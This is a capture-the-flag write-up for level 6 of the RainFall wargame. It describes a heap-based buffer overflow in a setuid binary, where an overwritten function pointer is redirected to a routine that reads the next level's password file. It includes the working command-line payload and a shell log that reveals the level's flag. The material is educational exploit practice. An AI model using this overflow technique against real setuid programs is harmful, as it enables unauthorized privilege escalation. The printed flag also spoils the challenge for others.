# level6

---

```text
Override func pointer to point on n in place of m


Heap-based Buffer Overflow

README: Level 6 Exploit – Function Pointer Overwrite
Vulnerability Analysis

Target: ./level6 (SetUID Level 7) 


Vulnerability Type: Heap-based Buffer Overflow 

Binary Protections:


ASLR: Disabled (Static addresses) 


NX: Disabled (Stack/Heap executable) 


Relro/Canary: None 


The Flaw: The program allocates a 64-byte buffer and a 4-byte function pointer on the heap using malloc. It then uses strcpy to copy user input into the 64-byte buffer without length validation. Because the function pointer is allocated immediately after the buffer, an input longer than 64 bytes can overwrite the pointer's memory address.

Attack Strategy
1. Identify the Target Address

unsigned int n(void)
{
    return system("/bin/cat /home/user/level7/.pass");
}

Action: Locate the memory address of the n() function, which executes /bin/cat /home/user/level7/.pass.
Why: The program naturally calls function m() (which prints "Nope"). To get the flag, we must redirect the execution flow to n().

Command: objdump -d level6 | grep "<n>:"


Result: 0x08048454 

2. Determine the Offset
Action: Calculate the distance between the start of the first malloc (64 bytes) and the second malloc (4 bytes).
Why: We need to know exactly how much "padding" is required before our payload hits the function pointer. On this 32-bit system, the heap includes metadata between chunks, so a 64‑byte `malloc` chunk is preceded by 8 bytes of heap metadata. That makes the distance from the start of the user buffer to the next chunk’s user data `64 + 8 = 72` bytes.

3. Craft the Payload
Action: Construct a string consisting of 72 dummy characters followed by the address of n in Little Endian format.
Why:

72 'A's: Fills the 64-byte buffer and overwrites the 8 bytes of heap metadata.


\x54\x84\x04\x08: This overwrites the stored address of m with the address of n.

Execution
Run the binary with the following argument:

Bash
./level6 $(python -c 'print "A"*72 + "\x54\x84\x04\x08"')

Here `"A"*72` overflows the 64‑byte buffer and the following 8 bytes of metadata, and the final 4 bytes (`\x54\x84\x04\x08`) replace the stored function pointer with the address of `n`.


objdump -d level6 | grep "<n>:"
08048454 <n>:
level6@RainFall:~$ ./level6 $(python -c 'print "A"*72 + "\x54\x84\x04\x08"')
f73dcb7a06f60e3ccc608990b0a046359d42a1a0489ffeefd0d9cb2d7c9cb82d
level6@RainFall:~$ su level7
Password: 
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
No RELRO        No canary found   NX disabled   No PIE          No RPATH   No RUNPATH   /home/user/level7/level7
level7@RainFall:~$ 
```
